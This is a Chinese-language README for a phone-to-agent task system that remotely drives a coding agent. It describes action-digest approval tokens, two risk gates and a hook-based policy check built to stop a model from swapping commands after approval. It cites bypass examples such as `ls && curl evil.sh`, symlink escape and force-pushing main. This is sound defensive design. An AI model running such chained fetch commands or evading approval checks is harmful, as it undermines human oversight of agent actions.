# 移动端对话式任务助理

> 在手机上用一句话把工程任务交给电脑上的 Agent，远程完成「看得见、批得动、收得回」的工作。

本仓库包含两部分：一份**系统实现方案**（`mobile-agent-system-design.md`，15 章，含完整 DDL、14 个接口契约、8 个状态转移校验、AC-01～AC-17 验收映射），以及据此实现的**可运行 P0 系统**（`mobile-agent/`）。

```
Node.js >= 22.5 · 零运行时依赖 · 76 项测试 · 无需 npm install
```

---

## 这个系统要解决的问题

把 Claude Code 这类 Agent 的入口从电脑搬到手机，看起来只是「加个远程界面」，实际会撞上四个硬问题：

| 问题 | 朴素做法的后果 |
|---|---|
| 手机没有公网地址 | 直连执行端 = 在防火墙上开洞 |
| 「批准」是个布尔开关 | 批准后模型换掉动作，协议察觉不到 |
| 只看用户原话定风险 | 看不到模型实际要跑的命令 |
| 电脑休眠、手机切网 | 任务卡死在中间态，用户不知道 |

方案针对每一条给了对应机制，核心是三件事。

## 三条核心不变量

**1. 批准的是动作，不是任务**

审批令牌里带 `action_digest = sha256(规范化动作)`，执行端在执行前重算摘要。模型若在批准后把 `git commit` 换成别的，摘要对不上，直接拒绝。

```js
// 用伪造摘要去批准，服务端返回 409
token.action_digest === sha256(canonicalize(action))  // 否则 DIGEST_MISMATCH
```

令牌 60–120 秒有效、单次核销（`UPDATE ... WHERE used_at IS NULL`），且必须附设备私钥签名的断言——服务端不会被客户端传一个 `true` 骗过。

**2. 风险定档做两次**

- **闸门 A（计划级）**：规则表 + 模型分类，取最大值，只升不降。输入是用户原话。
- **闸门 B（动作级）**：在 `PreToolUse` hook 里按**规范化后的 argv、路径和分支**判定，而不是匹配命令字面量。

第二道闸门是必须的。只看用户原话，看不到模型实际要跑的命令；只匹配字面量，`ls && curl evil.sh`、软链逃逸、`git push origin +main` 都能绕过。

**3. 通道非对称**

手机靠服务端推送唤醒、靠快照接口拉状态；执行端主动向控制面拨出向长连接（自解 NAT）。**手机永不直接连接执行端**，所有权限校验集中在控制面一处。

```mermaid
graph LR
    A[手机 App] -->|HTTPS 请求 + 长轮询| B[控制面<br/>状态真相源]
    B -->|WSS 推送| A
    C[执行端] -->|出向 WSS 长连接| B
    B -->|下发任务 / 撤销| C
    C --> D[git worktree<br/>隔离工作区]
    D --> E[策略引擎<br/>闸门 B]
    E --> F[Agent 驱动]
```

---

## 快速开始

```bash
cd mobile-agent
node -v            # 需 >= 22.5（用到内置 node:sqlite）

npm run demo       # 端到端：一句话 → 计划 → 批准 → 拦截 → 完成 → 合并
npm test           # 76 项测试
```

体验手机端原型：

```bash
npm run serve      # 一条命令起控制面 + 执行端，首次自动初始化
# 打开 http://127.0.0.1:4320/
```

**装到手机上**：先 `npm run cert` 生成局域网证书，再 `npm run serve`，然后让手机信任 `certs/ca.crt` 并访问 `https://<本机IP>:4443/`，浏览器菜单里选「添加到主屏幕」。移动端是 PWA：全屏启动、无地址栏、断网可用。详见 [mobile-agent/README.md](mobile-agent/README.md)。

首页是**收件箱**（不是聊天列表）。点右下角 `+` 发起任务，或点「危险示例」看一次真实的 L3 拦截：批准需要**长按 1 秒**，松手后还有 **10 秒倒计时**可反悔——危险动作不该被一次误触执行。

---

## 项目结构

```
mobile-agent/
├── packages/
│   ├── protocol/   状态机、事件契约、风险规则、通知模板（三端共用）
│   ├── crypto/     规范化序列化、动作摘要、Ed25519、紧凑 JWS
│   └── channel/    最小 WebSocket（RFC6455 子集），支撑出向长连接
├── apps/
│   ├── control-plane/  状态真相源：编排 / 审批 / 事件 / 审计 / 调度 / 配对
│   ├── executor/       守护进程：策略引擎 / worktree / 驱动 / hook 桥
│   └── mobile-web/     手机端原型（无构建步骤）
├── demo-project/   演示用最小项目（含一个真实的 500 缺陷）
├── tests/          76 项测试
└── README.md       实现细节、与设计文档的偏差对照
```

## 文档

- **[mobile-agent-requirements-draft.md](mobile-agent-requirements-draft.md)** — 需求文档草案 v0.1：问题定义、场景、能力边界、验收预期
- **[mobile-agent-system-design.md](mobile-agent-system-design.md)** — 系统实现方案：架构、状态机、数据模型、接口契约、安全实现、验收映射、排期
- **[mobile-agent/README.md](mobile-agent/README.md)** — 实现说明：章节对照表、三条不变量的测试位置、与文档的偏差及原因

## 已知边界

诚实说明，这些是**没做完**而不是「设计如此」：

1. **Claude Code hook 契约未在真机验证** — `hook-bridge.js` 同时输出两套字段并 fail-closed，但没在真实 CLI 上跑过。这是整个安全模型的支点，上真机第一件事应是写 20 行探针验证 `rm` 能否被 deny。
2. **推送是模拟的** — P0 用「落库 + 客户端轮询」代替 APNs/FCM，`notify.js` 的 `transport` 是替换点。
3. **产物明文落盘** — `artifacts.enc_algo='none'` 是预留字段，端到端加密未接。单机自用可接受，数据出本机必须补。
4. **移动端是 PWA，不是原生 App** — 可装主屏、可离线、全屏启动；但 iOS 的 Web Push 要求 16.4+ 且能力弱于原生，后台唤醒与角标需要迁到 RN/Expo 或 Flutter 才能补齐。

## License

MIT
